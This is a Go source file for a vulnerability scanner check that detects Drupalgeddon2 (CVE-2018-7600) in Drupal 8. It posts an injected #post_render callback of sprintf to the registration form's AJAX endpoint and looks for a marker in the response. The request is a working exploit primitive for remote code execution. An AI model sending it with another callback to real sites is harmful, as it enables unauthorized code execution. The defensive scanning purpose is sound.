package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Drupalgeddon2{}) }

const ruleDrupalgeddon2 = "app.drupal.cve-2018-7600"

// drupalPage recognizes Drupal 8 and later: its generator header and meta
// tag, and its JavaScript settings.
var drupalPage = regexp.MustCompile(`(?i)<meta name="Generator" content="Drupal|data-drupal-selector|drupal-settings-json`)

// Drupalgeddon2 checks Drupal 8 for CVE-2018-7600 (before 8.3.9, 8.4.6,
// and 8.5.1): form API requests carry render arrays whose "#" keys Drupal
// doesn't strip, so a #post_render callback names any PHP function, and
// the AJAX response renders what it returns. Exploited within hours of its
// disclosure, and still.
//
// On a Drupal site, it posts the registration form's AJAX request with a
// #post_render callback of sprintf on a markup of a random marker and
// "%%s-%s": sprintf turns those into "%s-Array" (the element's array as
// its argument), which the request doesn't contain. sprintf only formats
// a string; nothing else runs, and the request registers no one (the form
// isn't submitted). Validated on 8.5.0 and 8.5.1 (the standard profile) in
// test/labs/drupal.
type Drupalgeddon2 struct{}

func (Drupalgeddon2) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.drupal",
		Name: "Drupal render array injection (Drupalgeddon2, CVE-2018-7600)",
		Description: "On Drupal 8 sites, posts the registration form's AJAX request with a #post_render callback of " +
			"sprintf on a marker: the formatted marker in the response means any PHP function runs. Registers no one.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "drupal", "php", "rce"},
		Rules:         []string{ruleDrupalgeddon2},
	}
}

func (Drupalgeddon2) Run(ctx context.Context, env *engine.Env) error {
	drupal := false
	for _, ex := range pages(env) {
		if strings.HasPrefix(ex.Response.Header.Get("X-Generator"), "Drupal") || drupalPage.Match(ex.Body) {
			drupal = true
			break
		}
	}
	if !drupal {
		return nil
	}
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	marker := "yawast" + hex.EncodeToString(b)
	want := marker + "-%s-Array"
	register := env.Target.ResolveReference(&url.URL{Path: "/user/register",
		RawQuery: "element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"})
	form := url.Values{
		"form_id":              {"user_register_form"},
		"_drupal_ajax":         {"1"},
		"mail[#post_render][]": {"sprintf"},
		"mail[#type]":          {"markup"},
		"mail[#markup]":        {marker + "-%%s-%s"},
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, register.String(), strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = form.Encode()
	ev.Highlight = want
	ev.Data = map[string]string{"callback": "sprintf", "shown": "the AJAX response carried " + want + ", which sprintf made of the markup " +
		marker + "-%%s-%s: the #post_render callback ran"}
	env.Emit(finding.Finding{RuleID: ruleDrupalgeddon2, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: register.String(), Method: http.MethodPost, Parameter: "mail[#post_render][]", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
